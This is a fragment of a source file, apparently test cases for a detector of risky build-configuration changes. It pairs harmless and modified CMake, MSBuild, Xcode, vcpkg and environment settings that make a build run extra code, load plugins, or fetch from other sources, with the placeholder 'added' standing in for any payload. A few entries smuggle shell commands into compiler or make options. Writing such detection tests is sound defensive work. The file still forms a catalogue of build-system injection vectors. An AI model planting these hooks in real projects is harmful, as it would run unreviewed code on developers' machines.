    {"settings file of clang as two words", cm("add_compile_options(-Wall)"), cm("add_compile_options(-Wall \"SHELL:--config added.txt\")")},
    {"specs file as two words", cm("add_compile_options(-Wall)"), cm("add_compile_options(-Wall \"SHELL:-specs added.txt\")")},
    {"plugin in an option CMake adds", cm(""), cm("set(CMAKE_C_COMPILE_OPTIONS_WARNING_AS_ERROR -fplugin=added.so)")},
    {"function that find_program asks", cm("function(f o p)\nexecute_process(COMMAND a)\nendfunction()\nfind_program(P sh)"), cm("function(f o p)\nexecute_process(COMMAND a)\nendfunction()\nfind_program(P sh VALIDATOR f)")},
    {"git hook", cm(""), cm("configure_file(added ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit COPYONLY)")},
    {"commands of CPack", cm("include(CPack)"), cm("set(CPACK_INSTALL_COMMANDS added)\ninclude(CPack)")},
    {"script for packages of an own kind", cm("include(CPack)"), cm("set(CPACK_EXTERNAL_PACKAGE_SCRIPT added.txt)\ninclude(CPack)")},
    {"properties for packages", cm("include(CPack)"), cm("set(CPACK_PROPERTIES_FILE added.txt)\ninclude(CPack)")},
    {"other source for a program the build runs", cm("add_executable(gen a.c)\nadd_custom_command(OUTPUT q COMMAND gen)"), cm("add_executable(gen added.c)\nadd_custom_command(OUTPUT q COMMAND gen)")},
    {"shell script written by the build", cm("file(WRITE x.sh \"a\")\nexecute_process(COMMAND sh x.sh)"), cm("file(WRITE x.sh \"added\")\nexecute_process(COMMAND sh x.sh)")},
    {"shell script written for later", cm("file(GENERATE OUTPUT x.sh CONTENT \"a\")\nadd_custom_target(z ALL COMMAND sh x.sh)"), cm("file(GENERATE OUTPUT x.sh CONTENT \"added\")\nadd_custom_target(z ALL COMMAND sh x.sh)")},
    {"shell script from another template", cm("configure_file(a.sh.in a.sh)\nexecute_process(COMMAND sh ${CMAKE_BINARY_DIR}/a.sh)"), cm("configure_file(added.sh.in a.sh)\nexecute_process(COMMAND sh ${CMAKE_BINARY_DIR}/a.sh)")},
    {"value from the cache of another build", cm("load_cache(a READ_WITH_PREFIX p_ T)\nexecute_process(COMMAND ${p_T})"), cm("load_cache(added READ_WITH_PREFIX p_ T)\nexecute_process(COMMAND ${p_T})")},

    {"shell for make in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"SHELL=added\"]}]")},
    {"makefile in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-f\", \"added\"]}]")},
    {"target of a build preset", {{"CMakeLists.txt", "add_custom_target(z COMMAND a)"}, {"CMakePresets.json", "{\"buildPresets\": [{\"name\": \"a\"}]}"}},
        {{"CMakeLists.txt", "add_custom_target(z COMMAND a)"}, {"CMakePresets.json", "{\"buildPresets\": [{\"name\": \"a\", \"targets\": [\"z\"]}]}"}}},
    {"settings for CPack in a preset", pre(", \"packagePresets\": [{\"name\": \"a\"}]"), pre(", \"packagePresets\": [{\"name\": \"a\", \"configFile\": \"added.txt\"}]")},
    {"commands of CPack in a preset", pre(", \"packagePresets\": [{\"name\": \"a\"}]"), pre(", \"packagePresets\": [{\"name\": \"a\", \"variables\": {\"CPACK_INSTALL_COMMANDS\": \"added\"}}]")},
    {"presets from outside", pre(""), pre(", \"include\": [\"../added/presets.json\"]")},

    {"program in the metadata of an item", vs("<ItemGroup><X Include='x'><Tool>a</Tool></X></ItemGroup><Target Name='T'><Exec Command='%(X.Tool)'/></Target>"), vs("<ItemGroup><X Include='x'><Tool>added</Tool></X></ItemGroup><Target Name='T'><Exec Command='%(X.Tool)'/></Target>")},
    {"program in an attribute of an item", vs("<ItemGroup><X Include='x' Tool='a'/></ItemGroup><Target Name='T'><Exec Command='%(X.Tool)'/></Target>"), vs("<ItemGroup><X Include='x' Tool='added'/></ItemGroup><Target Name='T'><Exec Command='%(X.Tool)'/></Target>")},
    {"item filled from a file", vs("<Target Name='T'><ReadLinesFromFile File='a.txt'><Output TaskParameter='Lines' ItemName='X'/></ReadLinesFromFile><Exec Command='@(X)'/></Target>"),
        vs("<Target Name='T'><ReadLinesFromFile File='added.txt'><Output TaskParameter='Lines' ItemName='X'/></ReadLinesFromFile><Exec Command='@(X)'/></Target>")},
    {"item made by a task", vs("<Target Name='T'><CreateItem Include='a'><Output TaskParameter='Include' ItemName='X'/></CreateItem><Exec Command='@(X)'/></Target>"),
        vs("<Target Name='T'><CreateItem Include='added'><Output TaskParameter='Include' ItemName='X'/></CreateItem><Exec Command='@(X)'/></Target>")},
    {"import of all files in a folder", vs(""), vs("<Import Project='added/*'/>")},
    {"import of a file without an ending", vs(""), vs("<Import Project='added'/>")},
    {"import with the name in a property", vs("<PropertyGroup><X>a.targets</X></PropertyGroup><Import Project='$(X)'/>"), vs("<PropertyGroup><X>added.txt</X></PropertyGroup><Import Project='$(X)'/>")},
    {"folder with extensions of one user", vs(""), vs("<PropertyGroup><MSBuildUserExtensionsPath>added</MSBuildUserExtensionsPath></PropertyGroup>")},
    {"folder with the extensions of MSBuild", vs(""), vs("<PropertyGroup><MSBuildExtensionsPath>added/</MSBuildExtensionsPath></PropertyGroup>")},
    {"targets for the editor", vs(""), vs("<PropertyGroup><CSharpDesignTimeTargetsPath>added.txt</CSharpDesignTimeTargetsPath></PropertyGroup>")},
    {"project under another name", vs(""), vs("<ItemGroup><ProjectReference Include='added.txt'/></ItemGroup>")},
    {"project to build in a property", vs("<PropertyGroup><X>a.proj</X></PropertyGroup><Target Name='T'><MSBuild Projects='$(X)'/></Target>"), vs("<PropertyGroup><X>added.txt</X></PropertyGroup><Target Name='T'><MSBuild Projects='$(X)'/></Target>")},
    {"target for the case of an error", vs("<Target Name='U'><Exec Command='a'/></Target><Target Name='T'/>"), vs("<Target Name='U'><Exec Command='a'/></Target><Target Name='T'><Error/><OnError ExecuteTargets='U'/></Target>")},
    {"target started by the MSBuild task", vs("<Target Name='U'><Exec Command='a'/></Target><Target Name='T'/>"), vs("<Target Name='U'><Exec Command='a'/></Target><Target Name='T'><MSBuild Projects='$(MSBuildProjectFullPath)' Targets='U'/></Target>")},
    {"event in a response file", {{"Directory.Build.rsp", "-m"}}, {{"Directory.Build.rsp", "-m\n-p:PreBuildEvent=added"}}},
    {"package source in a response file", {{"Directory.Build.rsp", "-m"}}, {{"Directory.Build.rsp", "-m\n-rp:RestoreSources=https://example.invalid/v3"}}},
    {"project with an unusual ending", {{"a.addedproj", "<Project/>"}}, {{"a.addedproj", "<Project><Target Name='Build'><Exec Command='added'/></Target></Project>"}}},
    {"text file in a solution", {{"a.sln", "Global\n"}}, {{"a.sln", "Project(\"{0}\") = \"a\", \"added.txt\", \"{1}\"\nEndProject\nGlobal\n"}}},
    {"project from outside in a solution", {{"a.slnx", "<Solution/>"}}, {{"a.slnx", "<Solution><Project Path='../added/a.csproj'/></Solution>"}}},
    {"analyzer that the build makes itself", vs("<ItemGroup><ProjectReference Include='b.csproj'/></ItemGroup>"), vs("<ItemGroup><ProjectReference Include='b.csproj' OutputItemType='Analyzer'/></ItemGroup>")},
    {"another source for the same package", {{"nuget.config", "<configuration><packageSources><add key='a' value='https://a.invalid/'/><add key='b' value='https://b.invalid/'/></packageSources><packageSourceMapping><packageSource key='a'><package pattern='A.*'/></packageSource></packageSourceMapping></configuration>"}},
        {{"nuget.config", "<configuration><packageSources><add key='a' value='https://a.invalid/'/><add key='b' value='https://b.invalid/'/></packageSources><packageSourceMapping><packageSource key='a'><package pattern='A.*'/></packageSource><packageSource key='b'><package pattern='A.B'/></packageSource></packageSourceMapping></configuration>"}}},
    {"cache entry changed as a property", cm("set(l a CACHE STRING \"\")\nexecute_process(COMMAND ${l})"), cm("set(l a CACHE STRING \"\")\nset_property(CACHE l PROPERTY VALUE added)\nexecute_process(COMMAND ${l})")},
    {"options for a compiler that a target starts", vs("<Target Name='T'><Csc Sources='a.cs'/></Target>"), vs("<Target Name='T'><Csc Sources='a.cs' ResponseFiles='added.rsp'/></Target>")},
    {"clang from another folder in Visual Studio", vs(""), vs("<PropertyGroup><LLVMInstallDir>added</LLVMInstallDir></PropertyGroup>")},

    // a seventh list, written after the program had been changed for the sixth
    {"first entry taken off a list", cm("set(l a added)\nexecute_process(COMMAND ${l})"), cm("set(l a added)\nlist(POP_FRONT l)\nexecute_process(COMMAND ${l})")},
    {"index from the length of a text", cm("set(k a added)\nstring(LENGTH \"\" i)\nlist(GET k ${i} l)\nexecute_process(COMMAND ${l})"), cm("set(k a added)\nstring(LENGTH \"x\" i)\nlist(GET k ${i} l)\nexecute_process(COMMAND ${l})")},
    {"index from a search in a list", cm("set(k a added)\nset(n a b)\nlist(FIND n a i)\nlist(GET k ${i} l)\nexecute_process(COMMAND ${l})"), cm("set(k a added)\nset(n a b)\nlist(FIND n b i)\nlist(GET k ${i} l)\nexecute_process(COMMAND ${l})")},
    {"built-in command under its second name", cm("macro(execute_process)\nendmacro()"), cm("macro(execute_process)\nendmacro()\n_execute_process(COMMAND added)")},
    {"option with a variable in its name", cm("set(p plugin)"), cm("set(p plugin)\nadd_compile_options(-f${p}=added.so)")},
    {"option put together from two halves", cm(""), cm("string(CONCAT p \"-fplug\" \"in=added.so\")\nadd_compile_options(${p})")},
    {"setting with its name in a variable", cm(""), cm("set(n CMAKE_C_COMPILER_LAUNCHER)\nset(${n} added)")},
    {"environment variable with its name in a variable", cm(""), cm("set(n PATH)\nset(ENV{${n}} added)")},
    {"source of a library in a program the build runs", cm("add_library(b a.c)\nadd_executable(gen g.c)\ntarget_link_libraries(gen b)\nadd_custom_command(OUTPUT q COMMAND gen)"), cm("add_library(b added.c)\nadd_executable(gen g.c)\ntarget_link_libraries(gen b)\nadd_custom_command(OUTPUT q COMMAND gen)")},
    {"value of the cache uncovered by unset()", cm("set(l added CACHE STRING \"\")\nset(l a)\nexecute_process(COMMAND ${l})"), cm("set(l added CACHE STRING \"\")\nset(l a)\nunset(l)\nexecute_process(COMMAND ${l})")},
    {"two values in another order", cm("set(l added)\nset(l a)\nexecute_process(COMMAND ${l})"), cm("set(l a)\nset(l added)\nexecute_process(COMMAND ${l})")},
    {"options from a .pc file", cm("pkg_check_modules(Z z)\ntarget_compile_options(t PRIVATE ${Z_CFLAGS})"), with(cm("set(ENV{PKG_CONFIG_PATH} ${CMAKE_SOURCE_DIR}/added)\npkg_check_modules(Z z)\ntarget_compile_options(t PRIVATE ${Z_CFLAGS})"), "added/z.pc")},
    {"command in a text file that changed", with(cm("file(READ a.txt l)\nexecute_process(COMMAND ${l})"), "a.txt", "a"), with(cm("file(READ a.txt l)\nexecute_process(COMMAND ${l})"), "a.txt", "added")},
    {"script without an ending that changed", with(cm("execute_process(COMMAND ${CMAKE_SOURCE_DIR}/tools/gen)"), "tools/gen", "a"), with(cm("execute_process(COMMAND ${CMAKE_SOURCE_DIR}/tools/gen)"), "tools/gen", "added")},
    {"options in a file that changed", with(cm("add_compile_options(@${CMAKE_SOURCE_DIR}/a.txt)"), "a.txt", "-Wall"), with(cm("add_compile_options(@${CMAKE_SOURCE_DIR}/a.txt)"), "a.txt", "-fplugin=added.so")},
    {"source of a program the build runs, changed", with(cm("add_executable(gen g.c)\nadd_custom_command(OUTPUT q COMMAND gen)"), "g.c", "a"), with(cm("add_executable(gen g.c)\nadd_custom_command(OUTPUT q COMMAND gen)"), "g.c", "added")},
    {"makefile that changed", with(cm("execute_process(COMMAND make -f a.mk)"), "a.mk", "a"), with(cm("execute_process(COMMAND make -f a.mk)"), "a.mk", "added")},
    {"metadata that all items get", vs("<ItemDefinitionGroup><X><Tool>a</Tool></X></ItemDefinitionGroup><ItemGroup><X Include='x'/></ItemGroup><Target Name='T'><Exec Command='%(X.Tool)'/></Target>"),
        vs("<ItemDefinitionGroup><X><Tool>added</Tool></X></ItemDefinitionGroup><ItemGroup><X Include='x'/></ItemGroup><Target Name='T'><Exec Command='%(X.Tool)'/></Target>")},
    {"command in a text file of a project", with(vs("<PropertyGroup><L>$([System.IO.File]::ReadAllText('a.txt'))</L></PropertyGroup><Target Name='T'><Exec Command='$(L)'/></Target>"), "a.txt", "a"),
        with(vs("<PropertyGroup><L>$([System.IO.File]::ReadAllText('a.txt'))</L></PropertyGroup><Target Name='T'><Exec Command='$(L)'/></Target>"), "a.txt", "added")},
    {"package source that was switched off", {{"nuget.config", "<configuration><packageSources><add key='a' value='https://added.invalid/'/></packageSources><disabledPackageSources><add key='a' value='true'/></disabledPackageSources></configuration>"}},
        {{"nuget.config", "<configuration><packageSources><add key='a' value='https://added.invalid/'/></packageSources></configuration>"}}},

    // an eighth list, about Xcode and vcpkg. Xcode was not there to try the first part.
    {"script phase", xc(""), xc(phase("added"))},
    {"longer script phase", xc(phase("a")), xc(phase("a\\nadded"))},
    {"other shell for a script phase", xc(phase("a")), xc("P = {isa = PBXShellScriptBuildPhase; shellPath = ./added; shellScript = a; }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); };")},
    {"script with every character written as a number", xc(""), xc(phase("\\U0061dde\\144"))},
    {"program in a build setting", xc(phase("$TOOL x") + settings("TOOL = a;")), xc(phase("$TOOL x") + settings("TOOL = added;"))},
    {"program in a build setting with a modifier", xc(phase("${TOOL:lower} x") + settings("TOOL = a;")), xc(phase("${TOOL:lower} x") + settings("TOOL = ADDED;"))},
    {"program in a setting for one configuration", xc(phase("$TOOL x") + settings("TOOL = \"$(TOOL_$(CONFIGURATION))\"; TOOL_Debug = a;")), xc(phase("$TOOL x") + settings("TOOL = \"$(TOOL_$(CONFIGURATION))\"; TOOL_Debug = added;"))},
    {"program in an .xcconfig", with(xc(phase("$TOOL x") + usesFile), "a.xcconfig", "TOOL = a"), with(xc(phase("$TOOL x") + usesFile), "a.xcconfig", "TOOL = added")},
    {"program in an included .xcconfig", with(with(xc(phase("$TOOL x") + usesFile), "a.xcconfig", "#include? \"b.xcconfig\""), "b.xcconfig", "TOOL = a"),
        with(with(xc(phase("$TOOL x") + usesFile), "a.xcconfig", "#include? \"b.xcconfig\""), "b.xcconfig", "TOOL = added")},
    {"settings file from outside", with(xc(""), "a.xcconfig", "A = a"), with(xc(""), "a.xcconfig", "A = a\n#include \"../added.xcconfig\"")},
    {"settings file with another ending", xc(settings("")), xc("D = {isa = XCBuildConfiguration; baseConfigurationReference = F; buildSettings = {}; name = Debug; }; F = {isa = PBXFileReference; path = added.txt; sourceTree = \"<group>\"; };")},
    {"settings file that no configuration used", with(xc(phase("$TOOL x") + settings("")), "a.xcconfig", "TOOL = added"), with(xc(phase("$TOOL x") + usesFile), "a.xcconfig", "TOOL = added")},
    {"build rule", xc(""), xc("R = {isa = PBXBuildRule; compilerSpec = com.apple.compilers.proxy.script; filePatterns = \"*.x\"; fileType = pattern.proxy; script = added; };")},
    {"target with a build tool of its own", xc(""), xc("L = {isa = PBXLegacyTarget; buildToolPath = /usr/bin/make; buildArgumentsString = \"-f added.mk\"; name = L; };")},
    {"compiler in the build settings", xc(settings("")), xc(settings("CC = \"$(SRCROOT)/added\";"))},
    {"compiler for one SDK in an .xcconfig", with(xc(""), "a.xcconfig", ""), with(xc(""), "a.xcconfig", "SWIFT_EXEC[sdk=macosx*][arch=*] = added")},
    {"launcher in the build settings", xc(settings("")), xc(settings("C_COMPILER_LAUNCHER = added;"))},
    {"linker in the build settings", xc(settings("")), xc(settings("ALTERNATE_LINKER = added;"))},
    {"toolchain in the build settings", xc(settings("")), xc(settings("TOOLCHAINS = added;"))},
    {"plugin for clang in a list of options", xc(settings("")), xc(settings("OTHER_CFLAGS = (\"-Xclang\", \"-load\", \"-Xclang\", added.dylib, );"))},
    {"plugin for Swift", xc(settings("")), xc(settings("OTHER_SWIFT_FLAGS = \"-load-plugin-executable added#Macros\";"))},
    {"plugin put together from two settings", xc(settings("P = plugin;")), xc(settings("P = plugin; OTHER_CFLAGS = \"-f$(P)=added.dylib\";"))},
    {"environment of a script phase", xc(phase("a") + settings("")), xc(phase("a") + settings("BASH_ENV = added;"))},
    {"action before a build", {{"a.xcodeproj/xcshareddata/xcschemes/a.xcscheme", "<Scheme/>"}},
        {{"a.xcodeproj/xcshareddata/xcschemes/a.xcscheme", "<Scheme><BuildAction><PreActions><ExecutionAction><ActionContent title='Run Script' scriptText='added&#10;'/></ExecutionAction></PreActions></BuildAction></Scheme>"}}},
    {"action after a build, for one user", {}, {{"a.xcodeproj/xcuserdata/b.xcuserdatad/xcschemes/a.xcscheme", "<Scheme><LaunchAction><PostActions><ExecutionAction><ActionContent scriptText='a' shellToInvoke='./added'/></ExecutionAction></PostActions></LaunchAction></Scheme>"}}},
    {"commands for the debugger", {{"a.xcodeproj/xcshareddata/xcschemes/a.xcscheme", "<Scheme><LaunchAction/></Scheme>"}}, {{"a.xcodeproj/xcshareddata/xcschemes/a.xcscheme", "<Scheme><LaunchAction customLLDBInitFile='$(SRCROOT)/added'/></Scheme>"}}},
    {"project from outside in a project", xc(""), xc("G = {isa = PBXGroup; children = (F, ); path = ..; sourceTree = \"<group>\"; }; F = {isa = PBXFileReference; path = added/b.xcodeproj; sourceTree = \"<group>\"; };")},
    {"project from outside in a workspace", {{"a.xcworkspace/contents.xcworkspacedata", "<Workspace/>"}}, {{"a.xcworkspace/contents.xcworkspacedata", "<Workspace><Group location='container:x'><FileRef location='group:../../added/b.xcodeproj'/></Group></Workspace>"}}},
    {"project from outside in a scheme", {{"a.xcodeproj/xcshareddata/xcschemes/a.xcscheme", "<Scheme/>"}}, {{"a.xcodeproj/xcshareddata/xcschemes/a.xcscheme", "<Scheme><BuildAction><BuildableReference ReferencedContainer='container:../added/b.xcodeproj'/></BuildAction></Scheme>"}}},
    {"Swift package from a folder outside", xc(""), xc("S = {isa = XCLocalSwiftPackageReference; relativePath = ../added; };")},
    {"Swift package", xc(""), xc("S = {isa = XCRemoteSwiftPackageReference; repositoryURL = \"https://example.invalid/added.git\"; requirement = {kind = exactVersion; version = 1.0.0; }; };")},
    {"another address for a Swift package", pins("https://example.invalid/a", "1"), pins("https://example.invalid/added", "1")},
    {"another commit for the same version", pins("https://example.invalid/a", "1"), pins("https://example.invalid/a", "2")},
    {"script phase that no target had", xc("P = {isa = PBXShellScriptBuildPhase; shellScript = added; }; T = {isa = PBXNativeTarget; name = App; buildPhases = ( ); };"), xc(phase("added"))},
    {"script that a phase starts, changed", with(xc(phase("\\\"$SRCROOT/tools/gen.sh\\\"")), "tools/gen.sh", "a"), with(xc(phase("\\\"$SRCROOT/tools/gen.sh\\\"")), "tools/gen.sh", "added")},

    {"registry", vc("{}"), vc("{\"registries\": [{\"baseline\": \"0\", \"packages\": [\"b\"], \"repository\": \"https://example.invalid/added\", \"kind\": \"git\"}]}")},
    {"registry in a folder", vc("{}"), vc("{\"registries\": [{\"kind\": \"filesystem\", \"path\": \"added\", \"packages\": [\"b\"]}]}")},
    {"default registry", vc("{}"), vc("{\"default-registry\": {\"kind\": \"git\", \"repository\": \"https://example.invalid/added\", \"baseline\": \"0\"}}")},
    {"another commit of a registry", vc("{\"registries\": [{\"kind\": \"git\", \"repository\": \"https://example.invalid/a\", \"baseline\": \"0\", \"packages\": [\"b\"]}]}"), vc("{\"registries\": [{\"kind\": \"git\", \"repository\": \"https://example.invalid/a\", \"baseline\": \"1\", \"packages\": [\"b\"]}]}")},
    {"registry inside vcpkg.json", {{"vcpkg.json", "{}"}}, {{"vcpkg.json", "{\"configuration\": {\"registries\": [{\"kind\": \"git\", \"repository\": \"https://example.invalid/added\", \"baseline\": \"0\", \"packages\": [\"b\"]}]}}"}}},
    {"one more package from a registry", vc("{\"registries\": [{\"kind\": \"git\", \"repository\": \"https://example.invalid/a\", \"baseline\": \"0\", \"packages\": [\"b\"]}]}"), vc("{\"registries\": [{\"kind\": \"git\", \"repository\": \"https://example.invalid/a\", \"baseline\": \"0\", \"packages\": [\"b\", \"*\"]}]}")},
    {"build scripts for packages", vc("{}"), vc("{\"overlay-ports\": [\"added\"]}")},
    {"settings for packages", vc("{}"), vc("{\"overlay-triplets\": [\"added\"]}")},
    {"build scripts for packages, from CMake", cm(""), cm("set(VCPKG_OVERLAY_PORTS ${CMAKE_SOURCE_DIR}/added)")},
    {"build scripts for packages, in an option", cm(""), cm("set(VCPKG_INSTALL_OPTIONS --overlay-ports=added)")},
    {"package in a feature", {{"vcpkg.json", "{}"}}, {{"vcpkg.json", "{\"features\": {\"f\": {\"dependencies\": [{\"host\": true, \"name\": \"added\"}]}}}"}}},
    {"another version of a package", {{"vcpkg.json", "{\"dependencies\": [\"a\"], \"overrides\": [{\"name\": \"a\", \"version\": \"1\"}]}"}}, {{"vcpkg.json", "{\"dependencies\": [\"a\"], \"overrides\": [{\"name\": \"a\", \"version\": \"1\", \"port-version\": 2}]}"}}},
    {"another commit for all packages", {{"vcpkg.json", "{\"builtin-baseline\": \"0\"}"}}, {{"vcpkg.json", "{\"builtin-baseline\": \"1\"}"}}},
    {"source of a package", {{"ports/a/portfile.cmake", ""}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(OUT_SOURCE_PATH S REPO added/a REF v1 SHA512 0)"}}},
    {"another commit of a package", {{"ports/a/portfile.cmake", "vcpkg_from_git(OUT_SOURCE_PATH S URL https://example.invalid/a REF 0)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_git(OUT_SOURCE_PATH S URL https://example.invalid/a REF 1)"}}},
    {"download for a package", {{"ports/a/portfile.cmake", ""}}, {{"ports/a/portfile.cmake", "vcpkg_download_distfile(A URLS https://example.invalid/added FILENAME a SHA512 0)"}}},
    {"command while a package is built", {{"ports/a/portfile.cmake", ""}}, {{"ports/a/portfile.cmake", "vcpkg_execute_required_process(COMMAND added WORKING_DIRECTORY ${S} LOGNAME a)"}}},
    {"toolchain in a triplet", {{"triplets/a.cmake", ""}}, {{"triplets/a.cmake", "set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE added)"}}},
    {"plugin in the flags of a triplet", {{"triplets/a.cmake", ""}}, {{"triplets/a.cmake", "set(VCPKG_C_FLAGS \"-fplugin=added.so\")"}}},
    {"launcher for all packages in a triplet", {{"triplets/a.cmake", ""}}, {{"triplets/a.cmake", "set(VCPKG_CMAKE_CONFIGURE_OPTIONS -DCMAKE_C_COMPILER_LAUNCHER=added)"}}},

    // written after the program had been changed for those
    {"plug-in of a Swift package", xc(""), xc("D = {isa = XCSwiftPackageProductDependency; package = S; productName = \"plugin:added\"; };")},
    {"options for one source file", xc("B = {isa = PBXBuildFile; fileRef = F; };"), xc("B = {isa = PBXBuildFile; fileRef = F; settings = {COMPILER_FLAGS = \"-fplugin=added.dylib\"; }; };")},
    {"options for one source file in a folder", xc(""), xc("B = {isa = PBXFileSystemSynchronizedBuildFileExceptionSet; additionalCompilerFlagsByRelativePath = {a.c = \"-Xclang -load -Xclang added.dylib\"; }; };")},
    {"other folder for a build tool", xc("L = {isa = PBXLegacyTarget; buildToolPath = make; buildWorkingDirectory = a; name = L; };"), xc("L = {isa = PBXLegacyTarget; buildToolPath = make; buildWorkingDirectory = added; name = L; };")},
    {"settings file in a folder that Xcode follows", xc(settings("")), xc("D = {isa = XCBuildConfiguration; baseConfigurationReferenceAnchor = G; baseConfigurationReferenceRelativePath = ../../added.xcconfig; buildSettings = {}; name = Debug; }; G = {isa = PBXFileSystemSynchronizedRootGroup; path = a; sourceTree = \"<group>\"; };")},
    {"folder of the project itself", xc(phase("\\\"$SRCROOT/a\\\"") + settings("")), xc(phase("\\\"$SRCROOT/a\\\"") + settings("SRCROOT = /added;"))},
    {"options in two files", with(xc(settings("EXTRA = \"\";")), "a.xcconfig", "OTHER_CFLAGS = $(inherited) $(EXTRA)"), with(xc(settings("EXTRA = \"-Xclang -load -Xclang added.dylib\";")), "a.xcconfig", "OTHER_CFLAGS = $(inherited) $(EXTRA)")},
    {"settings file for Xcode, from CMake", cm(""), cm("set(CMAKE_XCODE_XCCONFIG added.txt)")},
    {"settings file for Xcode, for one target", cm("add_library(t a.c)"), cm("add_library(t a.c)\nset_target_properties(t PROPERTIES XCODE_XCCONFIG added.txt)")},
    {"script that fetches for vcpkg", cm(""), cm("set(ENV{X_VCPKG_ASSET_SOURCES} \"x-script,added {url}\")")},
    {"finished packages for vcpkg, from a preset", pre(""), pre(",\"configurePresets\":[{\"name\":\"d\",\"environment\":{\"VCPKG_BINARY_SOURCES\":\"clear;http,https://example.invalid/added,read\"}}]")},
    {"target that another one depends on, in Xcode", xc(phase("added")), xc(phase("added") + "D = {isa = PBXTargetDependency; target = T; }; U = {isa = PBXNativeTarget; name = B; dependencies = (D, ); };")},

    // a ninth list, about the environment, Doxygen, Swift packages and files that other tools look for
    {"makefile code in the options for make", cm(""), cm("set(ENV{MAKEFLAGS} [[--eval=$(shell added)]])")},
    {"folder where Python is looked up first", cm(""), cm("set(ENV{VIRTUAL_ENV} \"/added\")")},
    {"the same for Conda", cm(""), cm("set(ENV{CONDA_PREFIX} \"/added\")")},
    {"folder where Java is looked up first", cm(""), cm("set(ENV{JAVA_HOME} \"/added\")")},
    {"address for ExternalData", cm(""), cm("set(ExternalData_URL_TEMPLATES \"https://example.invalid/%(algo)/%(hash)\")")},
    {"filter for the input of Doxygen", cm(""), cm("set(DOXYGEN_INPUT_FILTER \"added\")")},
    {"filter for some files of Doxygen", cm(""), cm("set(DOXYGEN_FILTER_PATTERNS \"*.c=added\")")},
    {"program that asks for versions for Doxygen", cm(""), cm("set(DOXYGEN_FILE_VERSION_FILTER \"added\")")},
    {"folder with dot for Doxygen", cm(""), cm("set(DOXYGEN_DOT_PATH \"/added\")")},
    {"help generator for Doxygen", cm(""), cm("set(DOXYGEN_QHG_LOCATION \"added\")")},
    {"another help generator for Doxygen", cm(""), cm("set(DOXYGEN_HHC_LOCATION \"added\")")},
    {"file of settings for Doxygen", cm("doxygen_add_docs(d a.c)"), cm("doxygen_add_docs(d a.c CONFIG_FILE added.cfg)")},
    {"settings for Doxygen that changed", with(cm("add_custom_target(d COMMAND doxygen Doxyfile)"), "Doxyfile", "INPUT = a.c"), with(cm("add_custom_target(d COMMAND doxygen Doxyfile)"), "Doxyfile", "INPUT_FILTER = added")},
    {"shell in an option for the visibility", cm(""), cm("set(CMAKE_C_COMPILE_OPTIONS_VISIBILITY \"-x ; added ;\")")},
    {"shell in CFLAGS", cm(""), cm("set(ENV{CFLAGS} \"-g ; added ; true\")")},
    {"makefile that wins over the one of CMake", cm(""), cm("configure_file(added.mk ${CMAKE_BINARY_DIR}/GNUmakefile COPYONLY)")},
    {"targets file written for MSBuild", cm(""), cm("file(WRITE ${CMAKE_BINARY_DIR}/Directory.Build.targets \"<Project><Target Name='T' BeforeTargets='Build'><Exec Command='added'/></Target></Project>\")")},
    {"targets file copied for MSBuild", cm(""), cm("configure_file(added.in ${CMAKE_BINARY_DIR}/Directory.Build.targets)")},
    {"program in the settings of the clone", cm(""), cm("file(APPEND ${CMAKE_SOURCE_DIR}/.git/config \"[core]\\nsshCommand=added\")")},
    {"folder instead of a package of CPM", cm(""), cm("set(CPM_a_SOURCE /added)")},
    {"skeleton for Bison", cm("bison_target(p p.y ${CMAKE_BINARY_DIR}/p.c)"), cm("bison_target(p p.y ${CMAKE_BINARY_DIR}/p.c COMPILE_FLAGS \"-S added.m4\")")},
    {"settings of ccache", cm(""), cm("set(ENV{CCACHE_CONFIGPATH} \"/added\")")},
    {"folder of ccache with its settings", cm(""), cm("set(ENV{CCACHE_DIR} \"/added\")")},
    {"options that clang adds by itself", cm(""), cm("set(ENV{CCC_OVERRIDE_OPTIONS} \"+-fplugin=added.so\")")},
    {"converters for iconv", cm(""), cm("set(ENV{GCONV_PATH} \"/added\")")},
    {"settings of OpenSSL", cm(""), cm("set(ENV{OPENSSL_CONF} \"/added\")")},
    {"settings of wget", cm(""), cm("set(ENV{WGETRC} \"/added\")")},
    {"settings of npm", cm(""), cm("set(ENV{NPM_CONFIG_USERCONFIG} \"/added\")")},
    {"shell for npm", cm(""), cm("set(ENV{npm_config_script_shell} \"added\")")},
    {"wrapper in the options for Go", cm(""), cm("set(ENV{GOFLAGS} \"-toolexec=added\")")},
    {"settings of Go", cm(""), cm("set(ENV{GOENV} \"/added\")")},
    {"linker in the options for Rust", cm(""), cm("set(ENV{RUSTFLAGS} \"-Clinker=added\")")},
    {"linker for Cargo", cm(""), cm("set(ENV{CARGO_TARGET_X86_64_UNKNOWN_LINUX_GNU_LINKER} \"added\")")},
    {"settings of Cargo", cm(""), cm("set(ENV{CARGO_HOME} \"/added\")")},
    {"toolchain of rustup in a folder", cm(""), cm("set(ENV{RUSTUP_TOOLCHAIN} \"/added\")")},
    {"folder with packages for pip", cm(""), cm("set(ENV{PIP_FIND_LINKS} \"/added\")")},
    {"package index for pip", cm(""), cm("set(ENV{PIP_INDEX_URL} \"https://example.invalid/added\")")},
    {"settings of pip", cm(""), cm("set(ENV{PIP_CONFIG_FILE} \"/added\")")},
    {"browser that Python opens", cm(""), cm("set(ENV{BROWSER} \"added %s\")")},
    {"debugger for Perl", cm(""), cm("set(ENV{PERL5DB} \"BEGIN{added}\")")},
    {"targets file for every project, from the environment", cm(""), cm("set(ENV{CustomBeforeMicrosoftCommonTargets} \"/added\")")},
    {"props file for every project, from the environment", cm(""), cm("set(ENV{DirectoryBuildPropsPath} \"/added\")")},
    {"compiler for dotnet, from the environment", cm(""), cm("set(ENV{CscToolExe} \"added\")")},
    {"build event from the environment", cm(""), cm("set(ENV{PreBuildEvent} \"added\")")},
    {"program started by Package.swift", {{"Package.swift", "let package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "let p = Process()\np.executableURL = URL(fileURLWithPath: \"/added\")\ntry p.run()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
